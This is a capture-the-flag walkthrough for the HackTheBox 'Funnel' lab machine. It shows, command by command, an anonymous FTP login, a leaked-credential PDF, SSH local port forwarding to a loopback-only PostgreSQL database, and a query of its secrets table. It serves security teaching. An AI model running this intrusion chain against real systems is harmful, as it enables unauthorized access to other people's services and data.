# Funnel — HackTheBox Starting Point

> 🌐 **Web version (formatted with diagrams):** [imagitech.online/writeups/hackthebox/starting-point-tier-1](https://imagitech.online/writeups/hackthebox/starting-point-tier-1)

Funnel demonstrates the danger of anonymous FTP file leaks, discovering internal-only network services bound to `127.0.0.1`, and leveraging SSH local port forwarding to pivot into an otherwise unreachable PostgreSQL database.

- **Target services:** FTP (`21/tcp`), PostgreSQL (`5432/tcp`), SSH (`22/tcp`)
- **Key vulnerability & attack chain:**
  1. FTP allows anonymous login and exposes a welcome PDF containing database credentials.
  2. PostgreSQL is bound exclusively to `127.0.0.1` (loopback) on the target, preventing direct remote connections.
  3. SSH local port forwarding (`-L`) creates an encrypted tunnel from the local machine through the remote host directly to the internal PostgreSQL daemon.

---

## Enumeration

Perform an initial comprehensive service scan:

```bash
nmap -sV -sC <TARGET_IP>
```

Check FTP specifically for version information and default scripts:

```bash
nmap -p 21 -sV -sC <TARGET_IP>
```

Test for anonymous FTP access:

```bash
ftp <TARGET_IP>
```

When prompted for credentials, use `anonymous`:

```text
Name: anonymous
Password: anonymous
```

---

## FTP Information Gathering

Once authenticated to the FTP server, list files in the current directory:

```ftp
ls
pwd
```

Download the interesting `welcome.pdf` file:

```ftp
get welcome.pdf
bye
```

Extract and read the text from the downloaded PDF:

```bash
pdftotext welcome.pdf -
```

The PDF contains administrative orientation notes revealing database credentials:

```text
Username: christine
Password: funnel123#!#
```

---

## Local Service Discovery

Checking the target's listening ports (via an initial shell or SSH session):

```bash
ss -tulnp
```

Filter specifically for PostgreSQL's default port (`5432`):

```bash
ss -tulnp | grep :5432
```

Command output:

```text
tcp LISTEN 0 4096 127.0.0.1:5432 0.0.0.0:*
```

> [!WARNING]
> **Loopback Binding Explained**
> The address `127.0.0.1:5432` confirms PostgreSQL is running, but listening strictly on the host's loopback interface. Direct remote connections to `<TARGET_IP>:5432` will be rejected by the TCP stack. We need a tunnel.

---

## SSH Local Port Forwarding

Using the credentials obtained earlier, establish an SSH connection with a local port forward:

```bash
ssh -L 5433:127.0.0.1:5432 christine@<TARGET_IP>
```

*Keep this SSH terminal session open to maintain the tunnel active.*

> [!TIP]
> **Port Forwarding Syntax Breakdown**
> ```text
> ssh -L [LOCAL_BIND_PORT]:[DESTINATION_HOST]:[DESTINATION_PORT] user@gateway
> ```
> - `-L`: Specifies a local port forward.
> - `5433`: The local port opened on your attacking machine (using 5433 avoids collisions if local PostgreSQL is running on 5432).
> - `127.0.0.1`: The host to reach from the perspective of the SSH server (`funnel`).
> - `5432`: The target service port on that remote host.
> - Any traffic sent to `localhost:5433` on your machine is now securely tunneled over SSH and delivered directly to `127.0.0.1:5432` on the target.

---

## Connecting to PostgreSQL via the Tunnel

In a separate terminal on your attacking machine, connect to PostgreSQL pointing at your local forwarded port:

```bash
psql -h 127.0.0.1 -p 5433 -U christine -d postgres
```

Enter the password when prompted:

```text
funnel123#!#
```

---

## Database Enumeration & Flag Extraction

Once inside the PostgreSQL interactive prompt:

List all databases:

```sql
\l
```

Connect to the relevant database:

```sql
\c database_name
```

List tables in the current schema:

```sql
\dt
```

List tables across all schemas (including hidden or system schemas):

```sql
\dt *.*
```

Check current user context:

```sql
SELECT current_user;
```

Check current database context:

```sql
SELECT current_database();
```

Query the table containing sensitive data / flags:

```sql
SELECT * FROM secrets;
```

Extract the flag and submit it on HackTheBox!

![Funnel Pwned, 150 XP Earned](../../screenshots/funnel-solved.png)
